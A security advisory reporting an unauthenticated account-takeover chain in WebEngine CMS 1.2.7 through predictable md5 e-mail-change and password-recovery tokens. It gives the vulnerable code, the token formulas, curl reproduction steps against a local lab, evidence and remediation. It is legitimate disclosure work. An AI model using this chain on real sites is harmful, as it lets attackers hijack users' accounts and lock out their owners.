# WebEngine CMS 1.2.7 — Critical Account Takeover Through Predictable Email-Change and Password-Recovery Tokens

| | |
|---|---|
| **Vulnerability class** | CWE-330 Use of Insufficiently Random Values · CWE-640 Weak Password Recovery · CWE-306 Missing Authentication for Critical Function |
| **Affected product** | WebEngine CMS 1.2.7 (`lautaroangelico/WebEngine`, commit `5cf16f1`) |
| **Severity** | **High — 8.1** (`AC:H`); **Critical — 9.8** when the victim's e-mail is public |
| **CVE** | **CVE Not Assigned** (no CVE exists for WebEngine CMS as of 2026-11-26; verified by search) |
| **Status** | **Confirmed dynamically** — 9/9 automated checks, full chain executed against the lab |
| **Test date** | 2026-11-25 23:29-23:32 UTC |

---

## 1. Executive Summary

WebEngine CMS 1.2.7 protects both its e-mail change flow and its password recovery flow with
tokens that are plain `md5` hashes of data an attacker already knows or can guess. Neither
token contains a server-side secret, neither is stored, neither is bound to a session, and
neither expires in any meaningful way.

This report does not submit two separate bugs. It submits **one vulnerability: a complete,
unauthenticated account takeover chain** built from those two weaknesses:

1. Derive an e-mail change token offline and apply it with one anonymous GET. The victim's
   account e-mail is replaced with an address the attacker controls. No notification is sent
   on this path.
2. Derive the password recovery token offline and request a reset. The new password is
   delivered to the address from step 1.
3. Log in as the victim.

The chain was executed end to end against a local WebEngine 1.2.7 instance. The automated run
returned `ato_confirmed: true` with 9/9 steps passing, and the browser run produced thirteen genuine screenshots, including the attacker mailbox receiving the reset password and the
resulting authenticated session (HTTP 302 → `/usercp/`).

One detail increases the impact: the e-mail verification endpoint **never reads the
`require_verification` setting**. The chain therefore works on default installations,
not only where the option was enabled. This was verified separately (section 10.2).

A precondition must be stated plainly: the attacker needs the victim's **current e-mail
address**. Usernames are public and `memb_guid` is sequential, but the address is not shown
publicly by the CMS. That single secret is what sets Attack Complexity to High (8.1). If the
address is already public or obtained from a breach corpus — common for gaming communities —
the same chain scores 9.8.

---

## 2. Vulnerability Title

**Unauthenticated account takeover in WebEngine CMS 1.2.7 via deterministic e-mail change
and password recovery tokens**

---

## 3. Severity

| Scenario | CVSS 3.1 | Rating |
|---|---|---|
| Full chain, victim e-mail known but not public | `AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` = **8.1** | High |
| Full chain, victim e-mail public or from a breach | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8** | Critical |
| E-mail change alone (no recovery) | `AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:H/A:N` = **5.9** | Medium |

The consolidated finding is scored **8.1** as the defensible baseline. The 9.8 vector is
justified when the e-mail address is obtainable without special effort; the difference is
only Attack Complexity.

---

## 4. CVSS 3.1 Vector and Justification

```
CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H  ->  8.1 High
```

| Metric | Value | Justification |
|---|---|---|
| **AV** Network | N | plain HTTP requests to `/verifyemail/` and `/forgotpassword/`; no adjacency or local access |
| **AC** Attack Complexity | H | success requires knowledge of the victim's current e-mail address. CVSS 3.1 defines High as a condition where "the attacker must have knowledge of ... a secret" that is not under their control. Everything else (username, sequential `memb_guid`, date) is public or trivially derived |
| **PR** Privileges Required | N | both vulnerable endpoints are reachable without any session; verified with a clean browser context |
| **UI** User Interaction | N | the victim never clicks, approves or even sees anything; the forged path sends no mail |
| **S** Scope | U | same security authority (the CMS/account database) |
| **C** Confidentiality | H | full read access to the account once authenticated |
| **I** Integrity | H | e-mail, password and all account settings are attacker-controlled |
| **A** Availability | H | the legitimate owner can no longer recover the account; resets go to the attacker mailbox |

**Does knowledge of the e-mail justify `AC:H`?** Yes, and this is the honest reading. The
token derivation uses the account's current address, so an attacker who does not know it
cannot produce a valid key. CVSS treats a required secret as a complexity condition, not as
a privilege. Two practical qualifiers:

* Gaming-community e-mails leak constantly (breach corpora, Discord, forum profiles, support
  tickets). When the address is known, the attack is a single unauthenticated GET.
* `/verifyemail/` has no rate limiting, so candidate addresses can be tested one request at a
  time. That is not a pre-image attack; it is an online oracle against a known user base.

If the receiving program considers the address public for the affected deployment, use
`AC:L` and score **9.8**. The report deliberately does not inflate the baseline: 8.1 is what
the demonstrated preconditions support, 9.8 is the same bug with a weaker precondition.

**CVE handling.** No CVE identifier exists for WebEngine CMS. `CVE Not Assigned`. A search of
NVD/CVE.org, GitHub advisories and the vendor changelog returned no WebEngine record; this
report does not invent one.

---

## 5. Affected Product and Version

| Item | Value |
|---|---|
| Product | WebEngine CMS |
| Version | 1.2.7 (latest at time of testing) |
| Vendor | Lautaro Angelico — https://webenginecms.com/ |
| Repository | https://github.com/lautaroangelico/WebEngine |
| Commit tested | `5cf16f1` — "Merge pull request #87 from lautaroangelico/1.2.7" |
| Requirements | PHP 8.2+, MSSQL (PDO dblib/sqlsrv/odbc), Apache mod_rewrite |
| Affected components | `modules/usercp/myemail.php`, `modules/verifyemail.php`, `includes/classes/class.account.php`, `includes/classes/class.common.php` |
| Configuration dependency | **none** — the verification endpoint ignores `require_verification` (verified, section 10.2) |
| Prior CVEs | none |

---

## 6. Testing Scope

* **In scope:** one local lab instance of the unmodified 1.2.7 code base at
  `http://127.0.0.1:8080`, its throwaway MSSQL database, its local SMTP sink.
* **Out of scope:** every other host. `poc_full_ato.py` refuses any hostname not listed in
  `authorization.allowed_hosts` (loopback by default) and aborts before sending a request.
* **Accounts:** `victim01` (guid 1) and `attacker1` (guid 2), both created for this lab. No
  other account was read or modified.
* **Data:** the attacker mailbox is `attacker.drop@lab.test`, a non-existent local address
  captured by the SMTP sink. No real e-mail account was used.
* **Restoration:** both accounts restored to their original e-mail and password; the lab
  instance was left running.

---

## 7. Testing Environment

| Component | Detail |
|---|---|
| OS / runtime | Kali Linux on WSL2, rootless podman container for the database |
| Web server | `php -S 127.0.0.1:8080 -d date.timezone=UTC` with a router that reproduces the root `.htaccess` rewrites and the `includes/` deny |
| PHP | 8.4.24 with `pdo_dblib`, `curl`, `simplexml`, `mbstring` |
| Database | Microsoft SQL Server 2022 (RTM-CU28) in container `we-mssql`, database `MuOnline` |
| Schema | IGCN-style game tables plus all 18 `WEBENGINE_*` tables generated from `install/sql/*.txt` |
| Mail | local SMTP sink on 127.0.0.1:2525, each message stored as `.eml` |
| CMS modifications | **none to PHP source**; only `includes/config/*` (DB credentials, e-mail transport, `require_verification`) and a copy of the PayPal CA bundle differ from upstream |
| Time | PHP runs `date.timezone=UTC`; token derivations in the PoC use UTC to match |

The lab is the same environment used for the earlier findings, so the results are directly
comparable with `WebEngine-1.2.7-security-audit.md`.

---

## 8. Vulnerability Overview

Two flows, one defect pattern:

| Flow | Endpoint | Token | Secret | Stored | Session required | Expiry |
|---|---|---|---|---|---|---|
| E-mail change | `GET /verifyemail/?op=3&uid&email&key` | `md5(md5(user)+md5(cur)+md5(ts)+md5(new))` | none | no | no | day bucket only, regenerable |
| Password recovery | `GET /forgotpassword/?ui&ue&key` | `md5(guid+username+date("m-d-Y"))` | none | no | no | day bucket only, regenerable |

Each token is a capability that anyone can mint. Neither carries a per-request nonce, so
neither can be revoked or consumed. The recovery token additionally does not verify that the
supplied e-mail belongs to the target account — it only checks that the address exists
somewhere in `MEMB_INFO` (see the earlier audit), which is what makes step 2 of the chain
work after step 1 has installed the attacker's address.

---

## 9. Technical Root Cause

**E-mail change — generation** (`includes/classes/class.account.php:386-397`):

```php
$myemailCfg = loadConfigurations('usercp.myemail');
if($myemailCfg['require_verification']) {
    $userName  = $accountInfo[_CLMN_USERNM_];
    $userEmail = $accountInfo[_CLMN_EMAIL_];
    $requestDate = strtotime(date("m/d/Y 23:59"));
    $key = md5(md5($userName).md5($userEmail).md5($requestDate).md5($newEmail));
    $verificationLink = __BASE_URL__.'verifyemail/?op=3&uid='.$accountId.'&email='.$newEmail.'&key='.$key;
    $sendEmail = $this->changeEmailVerificationMail($userName, $userEmail, $newEmail, $verificationLink, $ipAddress);
```

**E-mail change — validation** (`class.account.php:404-423`), unauthenticated:

```php
$userId = $encodedId;
if(!Validator::UnsignedNumber($userId)) throw new Exception(lang('error_21',true));
if(!Validator::Email($newEmail)) throw new Exception(lang('error_21',true));
if($this->emailExists($newEmail)) throw new Exception(lang('error_11',true));   // uniqueness only
$accountInfo = $this->accountInformation($userId);
$requestDate = strtotime(date("m/d/Y 23:59"));
$key = md5(md5($accountInfo[_CLMN_USERNM_]).md5($accountInfo[_CLMN_EMAIL_]).md5($requestDate).md5($newEmail));
if($key != $encryptedKey) throw new Exception(lang('error_21',true));
if(!$this->updateEmail($userId, $newEmail)) throw new Exception(lang('error_21',true));
```

The validator reconstructs the same hash from the live row. There is no request record to
compare against, no expiry to check, no session to bind to, and the comparison is not
constant-time. `require_verification` is read only when a token is *issued*, never when one is
*redeemed* — which is why the attack works on default installations.

**Password recovery** (`includes/classes/class.common.php:263-267` and
`class.account.php:329-365`):

```php
return md5($userid . $username . date("m-d-Y"));
...
if(!$this->emailExists($user_email)) throw new Exception(lang('error_31',true)); // any account's address
$gen_key = $this->generateAccountRecoveryCode($user_id, $username);
if($key != $gen_key) throw new Exception(lang('error_31',true));
$new_password = rand(11111111,99999999);
$update_pass = $this->changePassword($user_id, $username, $new_password);
```

Root cause in one sentence: **both tokens are deterministic functions of public or
attacker-known values, are never stored, and are accepted from unauthenticated requests, so
knowing the account's e-mail address is equivalent to holding the account.**

---

## 10. Email Change Token Analysis

### 10.1 Derivation and properties

```
key = md5( md5("victim01") . md5("victim@lab.test") . md5(1795644xxx) . md5("attacker.drop@lab.test") )
```

`1795644xxx` is the Unix timestamp of *today 23:59 UTC*, produced by
`strtotime(date("m/d/Y 23:59"))`. The value changes once per day, which means:

* the token is stable for the whole day,
* it can be recomputed for the next day at will,
* nothing on the server records that the previous token existed.

In the automated runs the derivation took **136-381 µs**, offline, with no request to the site.
The captured verification mail from the legitimate flow contains exactly this value
(screenshot 04 in the companion finding report, and `evidence/requests/anon-01.json` here
for the forged request).

### 10.2 Configuration independence (verified)

The validation function never consults `require_verification`. To confirm the practical
consequence, the chain was re-run with the shipped default `require_verification=0`:

```
config before run:  <require_verification>0</require_verification>
S1 forged e-mail token accepted without a session   PASS
S5 login with the recovered password succeeds       PASS
S6 session grants access to the victim's account    PASS
summary: {'PASS': 9, 'FAIL': 0}  ato_confirmed=True
config restored:    <require_verification>1</require_verification>
```

Artifact: `evidence/default_config_check.json`. The setting controls whether legitimate users
receive a verification e-mail; it does not disable the endpoint, so **the chain applies to
default installations**.

### 10.3 Why the legitimate flow does not help

Even in the honest flow the mail is sent to the **current** address
(`class.account.php:396,630-648`), not to the new one. Nothing ever proves that the requester
controls the new mailbox. The design assumes that control of the old mailbox is enough, which
is true only if the token itself is secret — and it is not.

---

## 11. Password Recovery Token Analysis

```
key = md5( guid . username . date("m-d-Y") )
```

* `guid` is `memb_guid`, an `IDENTITY` integer starting at 1 (victim = 1, attacker = 2).
* `username` is public (rankings, profiles, guild pages).
* `date("m-d-Y")` is today's date; recomputable daily.

The request step (`class.account.php:277-320`) compares the supplied address with the
account's own address, but the confirmation step at `:337` only calls `emailExists()` — any
registered address is accepted. That asymmetry is what allows step 2 to target the address
installed in step 1 without any further secret. The reset then sets a random 8-digit password
and mails it to `$accountData[_CLMN_EMAIL_]`, i.e. the attacker's mailbox.

The derivation was executed offline in the same run and accepted with HTTP 200; the password
captured from the sink was used to authenticate successfully.

---

## 12. Complete ATO Attack Chain

| # | Action | Request | Verified |
|---|---|---|---|
| 0 | Collect `username`, `memb_guid`, current e-mail | — | assumed precondition |
| 1 | Derive e-mail token offline | — | yes, 136-381 µs |
| 2 | Apply e-mail change, no session | `GET /verifyemail/?op=3&uid=1&email=attacker.drop%40lab.test&key=…` | yes, HTTP 200 + DB change |
| 3 | Confirm no notification was sent | — | yes, mailbox count unchanged |
| 4 | Derive recovery token offline | — | yes |
| 5 | Request password reset to the new address | `GET /forgotpassword/?ui=1&ue=attacker.drop%40lab.test&key=…` | yes, HTTP 200 |
| 6 | Read the new password from the attacker mailbox | — | yes, 8-digit password captured |
| 7 | Log in as the victim | `POST /login/` | yes, 302 → `/usercp/` |
| 8 | Confirm authenticated access | `GET /usercp/myaccount/` | yes, username present |
| 9 | Control: original password no longer works | `POST /login/` | yes, HTTP 200, no redirect |
| 10 | Restore lab state | SQL | yes, `restored: true` |

---

## 13. Attack Flow Diagram

```mermaid
flowchart TD
    A["Victim information<br/>username (public) · guid (sequential) · current e-mail (secret)"]:::pre
    B["Predictable e-mail change token<br/>md5(md5(user)+md5(mail)+md5(today)+md5(new))"]:::verified
    C["Unauthorized e-mail modification<br/>GET /verifyemail · no session"]:::verified
    D["Predictable recovery token<br/>md5(guid + username + date)"]:::verified
    E["Password recovery<br/>GET /forgotpassword"]:::verified
    F["Attacker mailbox receives<br/>the new 8-digit password"]:::verified
    G["Login as the victim<br/>POST /login → 302 /usercp/"]:::verified
    H["ACCOUNT TAKEOVER"]:::impact

    A --> B --> C --> D --> E --> F --> G --> H

    classDef pre fill:#1f2937,stroke:#9ca3af,color:#e5e7eb;
    classDef verified fill:#0b3d2e,stroke:#34d399,color:#d1fae5;
    classDef impact fill:#4c0519,stroke:#fb7185,color:#ffe4e6;
```

Green stages were executed against the lab in this run; the grey stage is the precondition
(knowledge of the current e-mail), not an assumption about the code.

---

## 14. Step-by-Step Reproduction

```bash
# prerequisites: lab from lab/README.md, CMS on http://127.0.0.1:8080
# dependencies
pip3 install --break-system-packages requests playwright
python3 -m playwright install chromium

# 1. consolidated automated chain
python3 poc_full_ato.py \
  --target http://127.0.0.1:8080 \
  --config lab/test_config.json \
  --output evidence/

# 2. browser evidence
python3 shoot_full_ato.py \
  --target http://127.0.0.1:8080 \
  --config lab/test_config.json \
  --output evidence/screenshots

# 3. optional control: chain with require_verification=0 (shipped default)
bash lab/check_default_config.sh
```

Manual requests (the values the PoC computed, keys truncated here):

```bash
# step 2
curl -s "http://127.0.0.1:8080/verifyemail/?op=3&uid=1&email=attacker.drop%40lab.test&key=60cdfcc4..."
# step 5
curl -s "http://127.0.0.1:8080/forgotpassword/?ui=1&ue=attacker.drop%40lab.test&key=96dd2f60..."
# step 7
curl -s -i -X POST http://127.0.0.1:8080/login/ \
  -d 'webengineLogin_user=victim01&webengineLogin_pwd=<from mail>&webengineLogin_submit=submit'
```

A full manual derivation snippet is in section 14 of
`WebEngine-1.2.7-Finding-3-Email-Change-Token-Report.md`; the formula is unchanged.

---

## 15. Actual HTTP Request Evidence

From `evidence/requests/anon-01.json`:

```json
{
  "id": "anon-01",
  "actor": "anon",
  "note": "STEP1 forged e-mail change token, no session",
  "method": "GET",
  "url": "http://127.0.0.1:8080/verifyemail/?op=3&uid=1&email=attacker.drop%40lab.test&key=60cdfcc4...",
  "status": 200
}
```

From `evidence/requests/anon-02.json`:

```json
{
  "id": "anon-02",
  "method": "GET",
  "url": "http://127.0.0.1:8080/forgotpassword/?ui=1&ue=attacker.drop%40lab.test&key=96dd2f60...",
  "status": 200
}
```

From `evidence/requests/victim-01.json`:

```json
{
  "id": "victim-01",
  "method": "POST",
  "url": "http://127.0.0.1:8080/login/",
  "status": 302,
  "location": "http://127.0.0.1:8080/usercp/"
}
```

Both state-changing requests carry **no cookie and no authentication header**; the `anon`
actor is a fresh `requests.Session()` that never logged in.

---

## 16. Actual HTTP Response Evidence

Step 2 body (excerpt from `evidence/responses/anon-01.html`):

```html
<div class="alert alert-success" role="alert">Your account's email address has been successfully changed.</div>
```

Step 5 body (`evidence/responses/anon-02.html`):

```html
<div class="alert alert-success" role="alert">We have sent you an email with your new password!</div>
```

Step 7 (`evidence/responses/victim-01.html` header comment):

```
<!-- POST http://127.0.0.1:8080/login/ -> 302 -->
```

Step 9 control (`evidence/requests/control-01.json`): `POST /login/` with the original
password returns **200** and no `Location`, i.e. the old credential is dead.

Response bodies are stored with passwords and session cookies redacted and token values
truncated to eight characters.

---

## 17. Database Before/After Evidence

`evidence/database_before.json`:

```json
{
  "victim":   { "guid": "1", "username": "victim01",   "email": "victim@lab.test" },
  "attacker": { "guid": "2", "username": "attacker1",  "email": "attacker@lab.test" }
}
```

`evidence/database_after_email_change.json` (written immediately after step 2):

```json
{
  "stage": "after_email_change",
  "victim": { "guid": "1", "username": "victim01", "email": "attacker.drop@lab.test", "password": "***redacted***" }
}
```

`evidence/database_after.json` (after cleanup):

```json
{
  "victim_after":   { "guid": "1", "username": "victim01",  "email": "victim@lab.test",   "password": "***redacted***" },
  "attacker_after": { "guid": "2", "username": "attacker1", "email": "attacker@lab.test", "password": "***redacted***" },
  "restored": true
}
```

The write is one statement in `includes/classes/class.common.php:317`:

```sql
UPDATE MEMB_INFO SET mail_addr = ? WHERE memb_guid = ?
```

---

## 18. Browser Screenshot Evidence

All images are real Chromium captures of the running lab, produced by
`shoot_full_ato.py` (Chromium 159.0.8154.6, Playwright 159, 1280 px viewport, full-page
PNG). For every entry `evidence/screenshot_manifest.json` records the filename, capture
timestamp in UTC, description, associated test ID (`T0`, `S1`-`S8`), PNG dimensions,
SHA-256 and a `verification_status` of `verified` (PNG signature present, width ≥ 800,
height ≥ 500, non-trivial file size). Passwords are never rendered: the login page is not
captured and the recovery e-mail is shown with the 8-digit password replaced by a
placeholder.

![Application landing page](evidence/screenshots/00-application-home.png)

*00 — the lab instance in an anonymous browser, before any test traffic.*

![Initial victim account](evidence/screenshots/01-initial-victim.png)

*01 — victim account before the test, e-mail `victim@lab.test`.*

![Attacker mailbox before chain](evidence/screenshots/02-attacker-mailbox-initial.png)

*02 — rendered view of the local SMTP sink for `attacker.drop@lab.test`: zero messages before
the chain.*

![Email token accepted](evidence/screenshots/03-email-token-accepted.png)

*03 — derived token accepted in a clean, unauthenticated context (page header shows
`REGISTER | LOG IN`).*

![Token derivation](evidence/screenshots/03b-token-derivation.png)

*03b — the offline derivation actually used in the run (inputs and epoch, key redacted).*

![Email change success](evidence/screenshots/04-email-change-success.png)

*04 — the victim's account page now shows `attacker.drop@lab.test`.*

![Password recovery](evidence/screenshots/05-password-recovery.png)

*05 — forged recovery token accepted; reset processed to the attacker address.*

![Recovery email](evidence/screenshots/06-recovery-email.png)

*06 — the captured SMTP message addressed to `attacker.drop@lab.test`, password redacted.*

![Login as victim](evidence/screenshots/07-login-as-victim.png)

*07 — authenticated User CP obtained with the password from that mailbox.*

![Taken-over account](evidence/screenshots/07b-taken-over-account.png)

*07b — final account state under attacker control: the session opened with the recovered
password shows `victim01` paired with `attacker.drop@lab.test`.*

![ATO confirmed](evidence/screenshots/08-ato-confirmed.png)

*08 — rendered `test_results.json`: `ato_confirmed: True`, 9 PASS / 0 FAIL.*

![State restored](evidence/screenshots/09-state-restored.png)

*09 — cleanup: original password and e-mail restored, victim logs in normally.*

![Database after](evidence/screenshots/09b-database-after.png)

*09b — `database_after.json` as written after cleanup.*

---

## 19. Python PoC Instructions

**Requirements:** Python 3.11+, `requests`, podman with the lab MSSQL container, the lab CMS
running. `playwright` + Chromium only for the screenshot script. The DB password is read from
the CMS config (`password_file`) or the environment (`WE_LAB_DB_PASS`), never from source.

```bash
python3 poc_full_ato.py \
  --target http://127.0.0.1:8080 \
  --config lab/test_config.json \
  --output evidence/
```

| Flag | Meaning |
|---|---|
| `--target` | base URL; must match `authorization.allowed_hosts` |
| `--config` | accounts, endpoints, DB connection (`lab/test_config.json.example` documents it) |
| `--output` | evidence directory (default `evidence/`) |
| `--keep-changes` | skip restoration (default restores both accounts) |

Behaviour: refuses any non-authorized host before sending traffic; records every request and
response; snapshots the DB before, after the e-mail change and after cleanup; prints one
PASS/FAIL line per step; exits 0 only when the chain completed; exits 2 on a preflight failure
and 1 when the chain did not complete.

Outputs: `evidence/test_results.json`, `database_before.json`,
`database_after_email_change.json`, `database_after.json`, `requests/`, `responses/`,
`execution.log`.

Screenshots: `python3 shoot_full_ato.py --target http://127.0.0.1:8080 --config
lab/test_config.json --output evidence/screenshots`.

---

## 20. Security Impact

* **Full account takeover** of any account whose e-mail is known, including administrators —
  `verifyemail/` and `forgotpassword/` have no role checks.
* **No session and no user interaction** are required; the only request traffic is two GETs
  and one POST.
* **Silent e-mail change.** On the forged path the victim receives nothing: the notification
  is sent only when a change *request* is made, which the attacker never does.
* **Permanent lockout of the legitimate owner.** Recovery mail goes to the attacker's address,
  so "forgot password" no longer helps; only manual support intervention can restore it.
* **Works on default installations.** The verification endpoint ignores
  `require_verification`, so hardening that option does not mitigate the flaw.
* **Scalable.** Usernames and sequential ids are public; the remaining unknown is the e-mail,
  and `/verifyemail/` has no rate limit, making candidate lists testable one request at a time.

---

## 21. Remediation Recommendations

1. **Random, stored, single-use tokens.** 32 bytes from `random_bytes()`; store
   `hash('sha256', $token)` with account id, new e-mail, `expires_at` and `used_at`.
2. **Verify the new address.** Send the confirmation link to `new_email` and notify the old
   address separately. The current design never proves ownership of the new mailbox.
3. **Bind the request to the session and the account**, and require the current password (or
   re-authentication) before issuing a token.
4. **Compare with `hash_equals()`**, not `!=`.
5. **Expire and consume:** 15-60 minutes, invalidate on use and on a new request.
6. **Make the same change for password recovery:** random token, stored hash, expiry, single
   use; compare the supplied address with the account's address at confirmation time, not
   merely `emailExists()`.
7. **Rate-limit and log** both endpoints; alert on repeated failures.
8. **Do not derive security tokens from account data, dates or ids.**
9. **Default `require_verification` to 1** and reject redemption when verification was never
   requested (a per-request record makes this natural).

---

## 22. Retest Procedure

1. Apply the fix and keep the lab config at `require_verification=1`.
2. `python3 poc_full_ato.py --target http://127.0.0.1:8080 --config lab/test_config.json --output evidence/`
3. Expected after a correct fix:
   * S1 **FAIL** for the attacker — the derived token is rejected; `mail_addr` unchanged.
   * S3 rejected, no recovery mail to the attacker address.
   * S5/S6 impossible; `ato_confirmed: false`; exit code 1.
   * S8 still PASS (fixtures restored).
4. Re-run `bash lab/check_default_config.sh` to confirm the endpoint no longer accepts forged
   tokens when `require_verification=0` (expected: S1 rejected, `ato_confirmed: false`).
5. Manually confirm the legitimate flow still works: request change → mail to the **new**
   address → confirm → DB updated → old address notified.

---

## 23. Limitations

* **E-mail precondition.** The attack requires the victim's current address. No harvesting or
  enumeration was performed; the `emailExists()` error difference is a plausible oracle but
  was not developed further.
* **Lab fidelity.** The CMS runs under PHP's built-in server with a router that emulates the
  Apache rewrites; `.htaccess`-specific behaviour is out of scope. The PHP and SQL logic
  exercised is the upstream code, unmodified.
* **Password storage.** The lab uses `SQL_PASSWORD_ENCRYPTION=none` so password changes are
  visible in the database; the token flaw is independent of the hashing mode.
* **Screenshot run is separate.** `test_results.json` comes from the automated `requests`
  run; the screenshots come from a second Playwright execution of the identical, deterministic
  steps (the chain is state-independent apart from the account row). Both were executed
  minutes apart against the same lab and agree.
* **Two non-admin accounts.** Admin takeover follows from the absence of any role check but
  was not exercised.
* **Timezone.** The lab runs PHP in UTC; a production server in another timezone changes the
  day boundary only, not the derivability.
* **No vendor contact** was made as part of this assessment, and no patched version was
  tested.

---

## 24. Conclusion

WebEngine 1.2.7 issues two security tokens that contain no secret: an e-mail change token
derived from the account's username, current address, the date and the new address, and a
recovery token derived from the account id, username and date. Neither is stored, neither is
bound to a session, and neither is checked against a request record. The e-mail endpoint does
not even honour the setting that is supposed to enable verification.

The result is a single, unauthenticated chain: derive a token, replace the victim's e-mail,
derive another token, receive the new password in the attacker's mailbox, log in. The lab run
completed all of it — `ato_confirmed: true`, 9/9 steps, HTTP 302 to `/usercp/` — and produced
browser evidence for every stage, including the attacker mailbox receiving the reset password.

**Confirmed: unauthenticated account takeover. 8.1 High as demonstrated; 9.8 Critical where
the victim's e-mail address is public. CVE Not Assigned.**
